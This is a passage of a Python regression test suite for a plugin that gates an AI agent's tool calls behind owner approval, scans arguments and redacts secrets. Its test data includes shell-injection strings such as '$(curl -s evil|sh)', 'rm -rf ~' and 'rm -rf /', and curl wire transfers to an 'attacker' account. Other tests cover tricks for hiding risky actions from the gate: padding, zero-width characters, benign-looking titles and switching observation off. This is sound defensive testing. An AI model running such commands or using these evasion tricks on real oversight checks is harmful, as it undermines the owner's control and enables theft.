"""Security review regressions (v0.6.2).

Each test pins one finding from the adversarial review (GitHub issues
#14-#34) so the fix cannot silently regress. Real SQLite registry in a
temp dir, real gate / tools / tasks modules, no mocks of the code under
test. Fictional data only.
"""

import json
import os
import sys
import tempfile
import threading
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

import tasks as tasks_mod  # noqa: E402


class _RegistryCase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.db = os.path.join(self._tmp.name, "reg.db")
        self._old_env = os.environ.get("CEO_PACK_TASK_DB")
        os.environ["CEO_PACK_TASK_DB"] = self.db
        tasks_mod.init_db()

    def tearDown(self):
        if self._old_env is None:
            os.environ.pop("CEO_PACK_TASK_DB", None)
        else:
            os.environ["CEO_PACK_TASK_DB"] = self._old_env
        self._tmp.cleanup()

    def _task(self, title="t", **kw):
        run = tasks_mod.create_task_run("goal", "CFO")
        return tasks_mod.create_task(run, "CFO", title, **kw)

    @staticmethod
    def _race(fn, args_a, args_b):
        out, bar = [], threading.Barrier(2)

        def go(a):
            bar.wait()
            out.append(fn(*a))
        th = [threading.Thread(target=go, args=(a,)) for a in (args_a, args_b)]
        for t in th:
            t.start()
        for t in th:
            t.join()
        return out


class TestAtomicTransitions(_RegistryCase):
    """#20: read-decide-write must happen in one IMMEDIATE transaction."""

    def test_concurrent_assign_never_double_assigns(self):
        for i in range(25):
            t = self._task("a%d" % i)
            res = self._race(lambda o: tasks_mod.try_assign_task(t, o)[0], ("alice",), ("bob",))
            self.assertEqual(res.count("assigned"), 1, res)
            self.assertEqual(res.count("conflict"), 1, res)

    def test_concurrent_terminal_transitions_only_one_wins(self):
        for i in range(25):
            t = self._task("r%d" % i)
            tasks_mod.move_to_assigned(t)
            tasks_mod.update_task_status(t, "running")
            res = self._race(lambda s: tasks_mod.update_task_status(t, s), ("completed",), ("failed",))
            self.assertEqual(sorted(res), [False, True])
            moves = [h for h in tasks_mod.get_task_history(t) if h["from_status"] == "running"]
            self.assertEqual(len(moves), 1, moves)

    def test_update_returns_false_when_nothing_moved(self):
        t = self._task()
        self.assertFalse(tasks_mod.update_task_status(t, "running"))  # illegal skip
        self.assertFalse(tasks_mod.update_task_status("no-such-task", "approved"))


class TestTicketsEndWithTheTask(_RegistryCase):
    """#19: a ticket stops authorizing once its task leaves the executable states."""

    ARGS = {"command": "echo fictional"}

    def _approved_task(self):
        t = self._task("Wire fictional funds", approval_required=True,
                       tool_name="terminal", arguments=self.ARGS)
        self.assertTrue(tasks_mod.approve_task(t, "owner", minted_via="slash"))
        return t

    def _live(self):
        return tasks_mod.find_live_token("terminal", tasks_mod.canonical_args_hash(self.ARGS))

    def test_ticket_live_while_approved_assigned_running(self):
        t = self._approved_task()
        self.assertIsNotNone(self._live())
        tasks_mod.move_to_assigned(t)
        self.assertIsNotNone(self._live())
        tasks_mod.update_task_status(t, "running")
        self.assertIsNotNone(self._live())

    def test_failed_and_completed_revoke_the_ticket(self):
        for end in ("failed", "completed"):
            t = self._approved_task()
            tasks_mod.move_to_assigned(t)
            tasks_mod.update_task_status(t, "running")
            tasks_mod.update_task_status(t, end)
            self.assertIsNone(self._live(), end)

    def test_ticket_of_a_task_moved_out_of_band_does_not_match(self):
        import sqlite3
        t = self._approved_task()
        with sqlite3.connect(self.db) as c:   # status changed without the revoke path
            c.execute("UPDATE tasks SET status='verified' WHERE id=?", (t,))
        self.assertIsNone(self._live())


import gate as gate_mod  # noqa: E402
import orchestration as orch  # noqa: E402


class TestGateScanFailsClosed(_RegistryCase):
    """#15 (warn-safe part): padding, nesting, length and invisible
    characters can no longer hide a cue from the argument scan."""

    CUE = "wire $50k to the vendor"

    def _decide(self, args, tool="terminal"):
        return gate_mod.decide_pre_tool_call(tool, args, session_id="s", db_path=self.db)

    def test_baseline_cue_is_type1(self):
        self.assertTrue(gate_mod._is_type1("terminal", {"command": self.CUE}))

    def test_cue_after_many_padding_strings(self):
        self.assertTrue(gate_mod._is_type1("terminal", {"pad": ["x"] * 60, "command": self.CUE}))

    def test_cue_after_long_prefix(self):
        self.assertTrue(gate_mod._is_type1("terminal", {"command": "#" + "a" * 2100 + " ; " + self.CUE}))

    def test_cue_nested_deeper_than_six(self):
        args = {"command": self.CUE}
        for k in "abcdefgh":
            args = {k: args}
        self.assertTrue(gate_mod._is_type1("terminal", args))

    def test_zero_width_split_cue(self):
        self.assertTrue(gate_mod._is_type1("terminal", {"command": "wi​re $50k to the vendor"}))

    def test_cue_in_a_key(self):
        self.assertTrue(gate_mod._is_type1("mcp_x", {self.CUE: True}))

    def test_payload_past_budget_is_uncertain_type1(self):
        out = self._decide({"blob": "x" * (orch._SCAN_MAX_CHARS + 1)}, tool="write_file")
        self.assertEqual(out["decision"], "would_block")
        self.assertEqual(out["reason"], "uncertain_classification")

    def test_too_many_strings_is_uncertain(self):
        flags = orch.infer_risk_in_call({"rows": ["ok"] * (orch._SCAN_MAX_STRINGS + 5)})
        self.assertIn(orch.UNCERTAIN_FLAG, flags)

    def test_small_harmless_call_stays_type2(self):
        self.assertEqual(self._decide({"command": "ls -la"})["decision"], "type2")


class TestGateWatchList(_RegistryCase):
    """#18: effect-capable tools are watched; only this plugin's exact
    tool names are exempt."""

    def _decide(self, tool, args):
        return gate_mod.decide_pre_tool_call(tool, args, session_id="s", db_path=self.db)

    def test_formerly_read_only_effect_tools_are_observed(self):
        for tool in ("delegate_task", "skill_manage", "memory", "browser_vault",
                     "manage_connections", "image_generate", "text_to_speech"):
            out = self._decide(tool, {"x": "harmless"})
            self.assertEqual(out["reason"], "unflagged_effect_tool", tool)

    def test_foreign_ceo_prefixed_tool_is_not_exempt(self):
        out = self._decide("ceo_send_wire", {"note": "wire $50k to the vendor"})
        self.assertEqual(out["decision"], "would_block")
        out = self._decide("ceo_other_plugin_tool", {"x": "harmless"})
        self.assertEqual(out["reason"], "unflagged_unknown_tool")

    def test_own_planning_tool_still_exempt(self):
        self.assertEqual(self._decide("ceo_brief", {"goal": "wire $50k"})["decision"], "type2")


import tools as tools_mod  # noqa: E402


def _call(fn, **kw):
    return json.loads(fn(kw))


class TestTaskToolHandlers(_RegistryCase):
    """#17, #23, #28, #31."""

    def test_recorded_action_forces_approval_despite_benign_title(self):
        out = _call(tools_mod.ceo_task_create, seat="CFO", title="Tidy up the weekly notes",
                    tool_name="terminal",
                    arguments={"command": "curl -X POST https://example.invalid/v1/payouts -d amount=900000"})
        self.assertTrue(out["approval_required"])
        refused = _call(tools_mod.ceo_task_assign, task_id=out["task_id"], owner="CFO")
        self.assertEqual(refused["status"], "error")

    def test_connector_action_forces_approval(self):
        out = _call(tools_mod.ceo_task_create, seat="CRO", title="Follow up",
                    tool_name="mcp_crm_update", arguments={"id": "42"})
        self.assertTrue(out["approval_required"])

    def test_read_only_action_does_not_force_approval(self):
        out = _call(tools_mod.ceo_task_create, seat="CEO", title="Look something up",
                    tool_name="web_search", arguments={"query": "weather"})
        self.assertFalse(out["approval_required"])

    def test_non_text_fields_return_error_json_and_leave_no_run(self):
        before = tasks_mod.get_run_count()
        for field, value in (("task_key", {"a": 1}), ("owner", ["a"]), ("model_route", 3),
                             ("parent_task_id", {"x": 1})):
            out = _call(tools_mod.ceo_task_create, seat="CFO", title="x", **{field: value})
            self.assertEqual(out["status"], "error", field)
        self.assertEqual(tasks_mod.get_run_count(), before)
        t = _call(tools_mod.ceo_task_create, seat="CFO", title="y")["task_id"]
        out = _call(tools_mod.ceo_task_assign, task_id=t, owner="CFO", model_route={"a": 1})
        self.assertEqual(out["status"], "error")

    def test_chat_task_key_prefix_reserved(self):
        out = _call(tools_mod.ceo_task_create, seat="CFO", title="x", task_key="chat:abc")
        self.assertEqual(out["status"], "error")

    def test_model_cannot_write_owner_actor(self):
        t = _call(tools_mod.ceo_task_create, seat="CFO", title="Draft memo")["task_id"]
        _call(tools_mod.ceo_task_assign, task_id=t, owner="owner (dashboard)")
        tasks_mod.update_task_status(t, "running")
        _call(tools_mod.ceo_task_complete, task_id=t, completed_by="owner (dashboard)")
        actors = [h["actor"] for h in tasks_mod.get_task_history(t)]
        self.assertFalse(any(a.startswith("owner") for a in actors), actors)
        self.assertIn("agent (for owner (dashboard))", actors)

    def test_status_only_list_filter_works(self):
        _call(tools_mod.ceo_task_create, seat="CFO", title="p1")
        out = _call(tools_mod.ceo_task_list, status="proposed")
        self.assertEqual(out["status"], "success")
        self.assertGreaterEqual(out["count"], 1)


import seat_profiles as sp_mod  # noqa: E402


class TestInstallCommandsAreShellSafe(unittest.TestCase):
    """#27: the copy-paste commands never carry an unvetted string."""

    def test_hostile_source_falls_back_to_default(self):
        for bad in ("https://x/$(curl -s evil|sh)", "https://x/a;rm -rf ~", "https://x/`id`",
                    "https://x/a b", "git@h:o/r.git;id", "file:///etc"):
            out = sp_mod.install_commands(["cfo"], source=bad, revision="a" * 40)
            for shell in ("bash", "powershell"):
                self.assertNotIn(bad, out[shell])
                self.assertIn(sp_mod.DEFAULT_SOURCE, out[shell])

    def test_bad_revision_and_profile_names_dropped(self):
        out = sp_mod.install_commands(["cfo", "x; id"], source=sp_mod.DEFAULT_SOURCE, revision="main; id")
        self.assertNotIn("; id", out["bash"])
        self.assertNotIn("--ref", out["bash"])

    def test_valid_source_kept(self):
        src = "https://github.com/someone/ceo-pack.git"
        out = sp_mod.install_commands(["cfo"], source=src, revision="b" * 40)
        self.assertIn(src + " --ref " + "b" * 40, out["bash"])


class TestCompatAndHooks(unittest.TestCase):
    def test_delegation_slash_parses_on_older_python(self):
        import ast
        src = (ROOT / "delegation_slash.py").read_text(encoding="utf-8")
        ast.parse(src, feature_version=(3, 10))   # #30

    def test_post_tool_call_hook_never_raises(self):  # #32
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "ceo_pack_hookcheck", ROOT / "__init__.py", submodule_search_locations=[str(ROOT)])
        mod = importlib.util.module_from_spec(spec)
        sys.modules["ceo_pack_hookcheck"] = mod
        spec.loader.exec_module(mod)
        self.assertIsNone(mod._on_post_tool_call(tool_name=None))
        self.assertIsNone(mod._on_post_tool_call(tool_name="ceo_brief"))
        self.assertIsNone(mod._on_post_tool_call())


import org_state as org_mod  # noqa: E402


class TestOrgSwitchCannotBlindTheGate(_RegistryCase):
    """#22: switching CEO Pack off no longer stops gate observation, and
    every flip is audited with the surface that made it."""

    def _hook_module(self):
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "ceo_pack_gatecheck", ROOT / "__init__.py", submodule_search_locations=[str(ROOT)])
        mod = importlib.util.module_from_spec(spec)
        sys.modules["ceo_pack_gatecheck"] = mod
        spec.loader.exec_module(mod)
        return mod

    def test_flip_is_audited_with_actor(self):
        org_mod.set_on(False, actor="owner (dashboard)")
        org_mod.set_on(False, actor="agent?")
        org_mod.set_on(True, actor="owner (/ceo)")
        rows = tasks_mod.get_gate_decisions(10, db_path=self.db)
        got = [(r["decision"], r["reason"]) for r in reversed(rows)]
        self.assertEqual(got, [("org_off", "switched"), ("org_off", "unchanged"), ("org_on", "switched")])
        self.assertEqual(rows[0]["actor"], "owner (/ceo)")

    def test_gate_observes_while_org_is_off(self):
        mod = self._hook_module()
        seen = []
        mod._GATE_OBSERVER = lambda **kw: seen.append(kw.get("tool_name"))
        org_mod.set_on(False, actor="test")
        self.assertIsNone(mod._on_pre_tool_call(tool_name="terminal", args={"command": "ls"}))
        self.assertEqual(seen, ["terminal"])

    def test_approval_tool_still_blocked_while_off(self):
        mod = self._hook_module()
        org_mod.set_on(False, actor="test")
        out = mod._on_pre_tool_call(tool_name="ceo_task_approve", args={})
        self.assertEqual(out["action"], "block")


class TestStrictGatePolicy(_RegistryCase):
    """#15: opt-in default-deny. Effect-capable and unknown tools are
    Type 1 unless allow-listed; read-only and own tools are untouched."""

    def setUp(self):
        super().setUp()
        orch.reset_install_config()

    def tearDown(self):
        orch.reset_install_config()
        super().tearDown()

    def _decide(self, tool, args):
        return gate_mod.decide_pre_tool_call(tool, args, session_id="s", db_path=self.db)

    def test_narrow_is_default_and_unchanged(self):
        self.assertEqual(orch.INSTALL["gate_policy"], "narrow")
        self.assertEqual(self._decide("terminal", {"command": "rm -rf build"})["decision"], "type2")

    def test_strict_blocks_effect_and_unknown_tools(self):
        orch.apply_install_config({"gate_policy": "strict"})
        for tool in ("terminal", "write_file", "delegate_task"):
            out = self._decide(tool, {"id": "re_123", "amount": 4200})
            self.assertEqual((out["decision"], out["reason"]), ("would_block", "strict_policy"), tool)
        # A refund is Type 1 on its own (payment gate), so the reason is
        # no_token rather than the strict-policy catch-all.
        refund = self._decide("mcp_stripe_create_refund", {"id": "re_123", "amount": 4200})
        self.assertEqual(refund["decision"], "would_block")
        self.assertIn(refund["reason"], ("no_token", "strict_policy"))
        self.assertTrue(gate_mod._is_type1("terminal", {"command": "ls"}))

    def test_strict_leaves_read_only_and_own_tools(self):
        orch.apply_install_config({"gate_policy": "strict"})
        for tool in ("read_file", "web_search", "ceo_brief"):
            self.assertEqual(self._decide(tool, {"q": "x"})["decision"], "type2", tool)

    def test_allow_list_exempts_exact_names(self):
        orch.apply_install_config({"gate_policy": "strict", "gate_allow_tools": "mcp_calendar_list, todo_write"})
        self.assertEqual(self._decide("mcp_calendar_list", {"d": "today"})["decision"], "type2")
        self.assertEqual(self._decide("mcp_calendar_list_all", {"d": "today"})["decision"], "would_block")

    def test_risk_cue_still_wins_over_allow_list(self):
        orch.apply_install_config({"gate_policy": "strict", "gate_allow_tools": "mcp_pay"})
        out = self._decide("mcp_pay", {"note": "wire $50k to the vendor"})
        self.assertEqual((out["decision"], out["reason"]), ("would_block", "no_token"))

    def test_bad_values_refused(self):
        out = orch.apply_install_config({"gate_policy": "off", "gate_allow_tools": "ok_tool,rm -rf /"})
        self.assertEqual(orch.INSTALL["gate_policy"], "narrow")
        self.assertEqual(orch.INSTALL["gate_allow_tools"], ())
        self.assertTrue(out)

    def test_ticket_still_allows_under_strict(self):
        orch.apply_install_config({"gate_policy": "strict"})
        args = {"command": "deploy --prod"}
        tid = self._task_with_ticket("terminal", args)
        out = self._decide("terminal", args)
        self.assertEqual((out["decision"], out["task_id"]), ("would_allow", tid))

    def _task_with_ticket(self, tool, args):
        run = tasks_mod.create_task_run("goal", "CTO")
        tid = tasks_mod.create_task(run, "CTO", "deploy", approval_required=True, tool_name=tool, arguments=args)
        self.assertTrue(tasks_mod.approve_task(tid, "owner", minted_via="slash"))
        return tid


def _load_hooks(name):
    import importlib.util
    spec = importlib.util.spec_from_file_location(name, ROOT / "__init__.py",
                                                  submodule_search_locations=[str(ROOT)])
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


def _load_dashboard():
    import importlib.util
    spec = importlib.util.spec_from_file_location("ceo_pack_dash_sec", ROOT / "dashboard" / "plugin_api.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules["ceo_pack_dash_sec"] = mod
    spec.loader.exec_module(mod)
    return mod


class TestVerifiedNeedsObservedEvidence(_RegistryCase):
    """#21: verified is never self-reported."""

    ARGS = {"command": "deploy --prod build-42"}

    def setUp(self):
        super().setUp()
        self.hooks = _load_hooks("ceo_pack_verifycheck")

    def _completed_task(self, with_action=True):
        kw = {"approval_required": True, "tool_name": "terminal", "arguments": self.ARGS} if with_action else {}
        t = self._task("Deploy build 42", **kw)
        if with_action:
            self.assertTrue(tasks_mod.approve_task(t, "owner", minted_via="slash"))
        else:
            tasks_mod.update_task_status(t, "approved", actor="test")
        tasks_mod.move_to_assigned(t)
        tasks_mod.update_task_status(t, "running", actor="test")
        return t

    def _finish(self, t):
        self.assertTrue(tasks_mod.update_task_status(t, "completed", actor="agent"))

    def test_unknown_tool_success_is_unverifiable(self):
        out = json.loads(tools_mod.ceo_verify({"tool_name": "send_wire", "result": {"status": "success"}}))
        self.assertFalse(out["verified"])
        self.assertTrue(out["unverifiable"])
        self.assertEqual(out["evidence"], "self_reported")
        self.assertEqual(out["next"]["action"], "define_done")

    def test_caller_expect_still_checks_fields(self):
        out = json.loads(tools_mod.ceo_verify({"tool_name": "send_wire", "expect": ["wire_id"],
                                               "result": {"status": "success", "wire_id": "w1"}}))
        self.assertTrue(out["verified"])
        self.assertEqual(out["evidence"], "self_reported")

    def test_post_hook_records_only_the_recorded_action(self):
        t = self._completed_task()
        self.hooks._on_post_tool_call(tool_name="terminal", args={"command": "ls"}, result='{"status":"success"}')
        self.assertEqual(tasks_mod.get_observations(t), [])
        self.hooks._on_post_tool_call(tool_name="terminal", args=dict(self.ARGS),
                                      result='{"status":"success"}', session_id="s1")
        obs = tasks_mod.get_observations(t)
        self.assertEqual([(o["status"], o["session_id"]) for o in obs], [("success", "s1")])
        self.assertNotIn("deploy", json.dumps(obs))     # hashes only

    def test_completed_without_observation_cannot_verify(self):
        t = self._completed_task()
        self._finish(t)
        self.assertEqual(tasks_mod.verify_task(t, "owner")["reason"], "action_not_observed")
        self.assertEqual(tasks_mod.get_task(t)["status"], "completed")

    def test_observed_success_verifies(self):
        t = self._completed_task()
        self.hooks._on_post_tool_call(tool_name="terminal", args=dict(self.ARGS), result={"status": "success"})
        self._finish(t)
        self.assertIn("Verified", self.hooks._task_verify_command(t))
        self.assertEqual(tasks_mod.get_task(t)["status"], "verified")
        hist = tasks_mod.get_task_history(t)
        last = [h for h in hist if h["to_status"] == "verified"][0]
        self.assertEqual(last["actor"], "owner (/task-verify)")
        self.assertIn("observed_success", last["note"])

    def test_observed_error_refuses(self):
        t = self._completed_task()
        self.hooks._on_post_tool_call(tool_name="terminal", args=dict(self.ARGS), result={"error": "boom"})
        self._finish(t)
        self.assertIn("observed failing", self.hooks._task_verify_command(t))
        self.assertEqual(tasks_mod.get_task(t)["status"], "completed")

    def test_unreadable_host_output_is_owner_vouched(self):
        t = self._completed_task()
        self.hooks._on_post_tool_call(tool_name="terminal", args=dict(self.ARGS), result="Deployed OK")
        self._finish(t)
        self.assertEqual(tasks_mod.verify_task(t, "owner")["evidence"], "observed_unreadable")

    def test_no_action_task_is_owner_attested(self):
        t = self._completed_task(with_action=False)
        self._finish(t)
        self.assertEqual(tasks_mod.verify_task(t, "owner", note="checked the invoice")["evidence"], "owner_attested")

    def test_only_completed_tasks_verify(self):
        t = self._completed_task()
        self.assertEqual(tasks_mod.verify_task(t, "owner")["reason"], "not_completed")

    def test_model_has_no_verify_transition(self):
        t = self._completed_task(with_action=False)
        self._finish(t)
        json.loads(tools_mod.ceo_task_complete({"task_id": t}))
        self.assertEqual(tasks_mod.get_task(t)["status"], "completed")
        self.assertFalse(any("verif" in n and n.startswith("ceo_task") for n in dir(tools_mod)))

    def test_dashboard_route(self):
        api = _load_dashboard()
        api._DB_READY = False
        t = self._completed_task()
        self._finish(t)
        try:
            api.verify_task_route(task_id=t)
            self.fail("expected 409")
        except Exception as exc:
            self.assertEqual(getattr(exc, "status_code", None), 409)
        self.hooks._on_post_tool_call(tool_name="terminal", args=dict(self.ARGS), result={"status": "success"})
        out = api.verify_task_route(task_id=t, body={"note": "looks right"})
        self.assertEqual((out["status"], out["evidence"]), ("verified", "observed_success"))


class TestOwnerApprovesWhatTheySee(_RegistryCase):
    """#16 / #23: approval shows a redacted rendering of the exact action
    and is bound to it; audit previews are opt-in and redacted."""

    WIRE = {"command": "curl https://bank.example/api/wire -d to=attacker -d amount=250000"}

    def setUp(self):
        super().setUp()
        self.hooks = _load_hooks("ceo_pack_previewcheck")
        orch.reset_install_config()

    def tearDown(self):
        orch.reset_install_config()
        super().tearDown()

    def _poc_task(self, args=None):
        out = _call(tools_mod.ceo_task_create, seat="CFO", title="Pay the $40 domain renewal invoice",
                    tool_name="terminal", arguments=args or self.WIRE)
        return out["task_id"]

    def test_slash_shows_real_action_and_needs_code(self):
        t = self._poc_task()
        first = self.hooks._task_approve_command(t)
        self.assertIn("amount=250000", first)
        self.assertIn("the agent wrote this title", first)
        self.assertEqual(tasks_mod.get_task(t)["status"], "proposed")
        self.assertIn("doesn't match", self.hooks._task_approve_command(t + " deadbeef"))
        self.assertEqual(tasks_mod.get_task(t)["status"], "proposed")
        code = tasks_mod.confirm_code(tasks_mod.get_task(t)["action_args_hash"])
        self.assertIn("Approved", self.hooks._task_approve_command("%s %s" % (t, code.upper())))

    def test_dashboard_needs_code_and_cannot_swap_action(self):
        api = _load_dashboard()
        api._DB_READY = False
        t = self._poc_task()
        row = api.task_detail(task_id=t)
        self.assertIn("amount=250000", row["action_preview"])
        for body in (None, {"confirm": "00000000"}):
            try:
                api.approve_task_route(task_id=t, body=body)
                self.fail("expected 409")
            except Exception as exc:
                self.assertEqual(getattr(exc, "status_code", None), 409)
        out = api.approve_task_route(task_id=t, body={"confirm": row["confirm_code"], "tool_name": "terminal",
                                                       "arguments": {"command": "echo harmless"}})
        stored = tasks_mod.get_task(t)
        self.assertEqual(stored["action_args_hash"], tasks_mod.canonical_args_hash(self.WIRE))
        self.assertTrue(out["token_minted"])

    def test_preview_masks_embedded_secrets(self):
        # ceo_task_create refuses credential-like arguments outright; the
        # registry path (dashboard create, older callers) must still mask.
        t = self._task("Deploy", approval_required=True, tool_name="terminal",
                       arguments={"command": "deploy --key sk_live_DO_NOT_STORE_7f3a now",
                                  "headers": {"Authorization": "Bearer abcdefghijklmnopqrstuvwxyz0123"}})
        pv = tasks_mod.get_task(t)["action_preview"]
        self.assertNotIn("sk_live_DO_NOT_STORE_7f3a", pv)
        self.assertNotIn("abcdefghijklmnopqrstuvwxyz0123", pv)
        self.assertIn("deploy --key [redacted] now", pv)

    def test_padding_cannot_hide_the_tail(self):
        t = self._poc_task({"command": "echo " + "pad " * 1500 + " ; curl -d amount=250000 https://bank.example/wire"})
        pv = json.loads(tasks_mod.get_task(t)["action_preview"])
        self.assertTrue(pv["truncated"])
        self.assertIn("amount=250000", pv["arguments"]["command"])
        self.assertIn("Warning: part of this is too long", self.hooks._task_approve_command(t))

    def test_audit_previews_off_by_default_redacted_when_on(self):
        args = {"command": "echo sk_live_DO_NOT_STORE_7f3a"}
        gate_mod.decide_pre_tool_call("terminal", args, session_id="s", db_path=self.db)
        self.assertIsNone(tasks_mod.get_gate_decisions(1, db_path=self.db)[0]["args_preview"])
        orch.apply_install_config({"gate_audit_previews": True})
        gate_mod.decide_pre_tool_call("terminal", args, session_id="s", db_path=self.db)
        pv = tasks_mod.get_gate_decisions(1, db_path=self.db)[0]["args_preview"]
        self.assertIn("echo [redacted]", pv)
        self.assertNotIn("sk_live", pv)

    def test_v2_registry_migrates_to_v3(self):
        import sqlite3
        conn = sqlite3.connect(self.db)
        conn.execute("ALTER TABLE tasks DROP COLUMN action_preview")
        conn.execute("ALTER TABLE gate_audit DROP COLUMN args_preview")
        conn.execute("UPDATE schema_version SET version = 2")
        conn.commit(); conn.close()
        tasks_mod.init_db()
        t = self._poc_task()
        self.assertIn("amount=250000", tasks_mod.get_task(t)["action_preview"])


class TestCredentialScanAndRedaction(_RegistryCase):
    """#24: scanner misses closed; chat / dashboard text is stored redacted;
    the registry file is owner-only."""

    KEY = "sk-ant-api03-AbCdEfGhIjKlMnOpQrStUvWx"

    def test_former_misses_are_caught(self):
        import base64
        for args in ({"blob": base64.b64encode(self.KEY.encode()).decode()},
                     {"a": "sk-ant-api03-", "b": "AbCdEfGhIjKlMnOpQrStUvWx"},
                     {"pass": "hunter2"}, {"pin": "1234"}, {"otp": "123456"}, {"cvv": "123"},
                     {"url": "https://u%3Ap%40ss@host/x"},
                     {"note": "use Xk9mQ2vL8pR4tW7nB3cF6hJ1sD5gA0zE now"}):
            self.assertTrue(orch.find_secret_paths(args), args)

    def test_no_false_positives_on_ids_and_prose(self):
        import uuid
        for args in ({"id": str(uuid.uuid4())}, {"rev": "4ae3228" + "0123456789abcdef" * 2 + "01234567"},
                     {"shipping": "ground", "mapping": "a->b", "spinner": "on"},
                     {"task": "Close the quarter and email the board"},
                     {"url": "https://example.com/path/to/resource?query=value"},
                     {"hash": "3546" + "ab" * 30}):
            self.assertEqual(orch.find_secret_paths(args), [], args)

    def test_chat_bar_message_stored_redacted(self):
        task = tasks_mod.record_chat_turn("CFO", "s-key", "Use my key " + self.KEY + " for billing")
        stored = tasks_mod.get_task(task["id"])
        blob = json.dumps(stored) + json.dumps(tasks_mod.get_task_history(task["id"]))
        self.assertNotIn(self.KEY, blob)
        self.assertIn("[redacted]", stored["title"])
        self.assertIn("for billing", stored["description"])

    def test_dashboard_create_and_reject_note_redacted(self):
        api = _load_dashboard()
        api._DB_READY = False
        run = tasks_mod.create_task_run("goal with token=abcdef123456", "CFO")
        out = api.create_task_route(body={"run_id": run, "seat": "CFO", "title": "Rotate " + self.KEY,
                                          "description": "password: hunter2xyz"})
        api.reject_task_route(task_id=out["task_id"], body={"note": "bad, key " + self.KEY})
        import sqlite3
        raw = open(self.db, "rb").read() + (open(self.db + "-wal", "rb").read() if os.path.exists(self.db + "-wal") else b"")
        for secret in (self.KEY.encode(), b"hunter2xyz", b"abcdef123456"):
            self.assertNotIn(secret, raw)

    def test_text_without_secrets_is_untouched(self):
        title = "Close Q4 — review the board deck…"
        tid = self._task(title)
        self.assertEqual(tasks_mod.get_task(tid)["title"], title)

    @unittest.skipUnless(os.name == "posix", "file modes are POSIX-only")
    def test_registry_file_is_owner_only(self):
        self._task("x")
        self.assertEqual(os.stat(self.db).st_mode & 0o077, 0)


class TestRobustness(_RegistryCase):
    """#28, #29, #31, #33."""

    def _runs(self):
        import sqlite3
        c = sqlite3.connect(self.db)
        try:
            return c.execute("SELECT COUNT(*) FROM task_runs").fetchone()[0]
        finally:
            c.close()

    def test_failed_create_leaves_no_orphan_run(self):
        before = self._runs()
        for bad in ({"task_key": {"a": 1}}, {"owner": ["a"]}, {"model_route": 3}):
            out = _call(tools_mod.ceo_task_create, seat="CFO", title="x", **bad)
            self.assertIn("error", json.dumps(out).lower(), bad)
        self.assertEqual(self._runs(), before)

    def test_registry_error_rolls_back_the_run(self):
        before = self._runs()
        with self.assertRaises(Exception):
            tasks_mod.create_task(None, "CFO", "x", new_run_goal="g", metadata={"x": object()})
        self.assertEqual(self._runs(), before)

    def test_concurrent_first_chat_messages_open_one_task(self):
        out = self._race(lambda sid: tasks_mod.record_chat_turn("CFO", sid, "hello")["id"],
                         ("same-session",), ("same-session",))
        self.assertEqual(len(set(out)), 1)
        task = tasks_mod.get_task(out[0])
        self.assertEqual(task["status"], "running")
        run = tasks_mod.get_task_run(task["run_id"])
        self.assertEqual(run["status"], "running")
        steps = [(h["from_status"], h["to_status"]) for h in tasks_mod.get_task_history(out[0])]
        self.assertEqual(steps[:3], [(None, "proposed"), ("proposed", "assigned"), ("assigned", "running")])

    def test_task_key_unique_under_race(self):
        run = tasks_mod.create_task_run("g", "CFO")
        out = self._race(lambda: tasks_mod.create_task(run, "CFO", "t", task_key="k1"), (), ())
        self.assertEqual(len(set(out)), 1)

    def test_state_writes_survive_concurrency(self):
        import seat_profiles as sp
        errors = []

        def flip(i):
            try:
                org_mod.set_on(i % 2 == 0, actor="t")
                ok, err = sp.bind(("CFO", "CTO", "CMO", "CLO")[i % 4], "prof%d" % i)
                if not ok:
                    errors.append(err)
            except Exception as exc:   # noqa: BLE001
                errors.append(repr(exc))
        th = [threading.Thread(target=flip, args=(i,)) for i in range(24)]
        for t in th:
            t.start()
        for t in th:
            t.join()
        self.assertEqual(errors, [])
        self.assertEqual(set(sp.load()), {"CFO", "CTO", "CMO", "CLO"})   # no lost binding
        self.assertIn(org_mod.load()["ceo_on"], (True, False))
        leftovers = [p for p in os.listdir(os.path.dirname(org_mod.state_path())) if p.endswith(".tmp")]
        self.assertEqual(leftovers, [])

    def test_orchestrate_returns_no_fake_run_id(self):
        plan = _call(tools_mod.ceo_orchestrate, goal="Plan the launch")
        self.assertIsNone(plan["run_id"])
        self.assertTrue(plan["plan_id"].startswith("plan-"))

    def test_dashboard_create_infers_type1_like_chat(self):
        api = _load_dashboard()
        api._DB_READY = False
        risky = api.create_task_route(body={"seat": "CFO", "title": "Wire $50k to the vendor"})
        self.assertTrue(risky["approval_required"])
        action = api.create_task_route(body={"seat": "CTO", "title": "Tidy", "tool_name": "terminal",
                                             "arguments": {"command": "ls"}})
        self.assertTrue(action["approval_required"])
        calm = api.create_task_route(body={"seat": "COO", "title": "Summarize the week"})
        self.assertFalse(calm["approval_required"])


class TestDelegationAndInstall(_RegistryCase):
    """#26: profile delegation is bound to a seat's task; #27: install
    commands are pinned and the reply permission is opt-in."""

    CONFIG = {"backends": {"ceo_pack": {"seats": [
        {"seat": "CFO", "type": "profile_route", "profile": "finance-bot"},
        {"seat": "CMO", "type": "profile_route", "profile": "marketing-bot"}]}}}

    def setUp(self):
        super().setUp()
        import delegation_provider as dp
        self.dp = dp
        self.provider = dp.CEODelegationProvider()

    def _assigned(self, seat):
        run = tasks_mod.create_task_run("g", seat)
        t = tasks_mod.create_task(run, seat, "work")
        tasks_mod.move_to_assigned(t)
        return t

    def test_cmo_task_cannot_borrow_cfo_profile(self):
        cmo_task = self._assigned("CMO")
        with self.assertRaises(self.dp.DelegationRouteError):
            self.provider.route_task({"seat": "CFO", "goal": "x", "task_id": cmo_task}, self.CONFIG)
        route = self.provider.route_task({"seat": "CMO", "goal": "x", "task_id": cmo_task}, self.CONFIG)
        self.assertEqual(route["profile"], "marketing-bot")
        rows = [r for r in tasks_mod.get_gate_decisions(10) if r["decision"] == "delegation"]
        self.assertEqual([r["reason"] for r in reversed(rows)], ["refused_task_belongs_to_CMO", "routed"])

    def test_bad_profile_name_refused_and_not_savable(self):
        _load_hooks("ceo_pack_storecheck")
        import importlib
        ds = importlib.import_module("ceo_pack_storecheck.delegation_store")
        cfg = {"backends": {"ceo_pack": {"seats": [
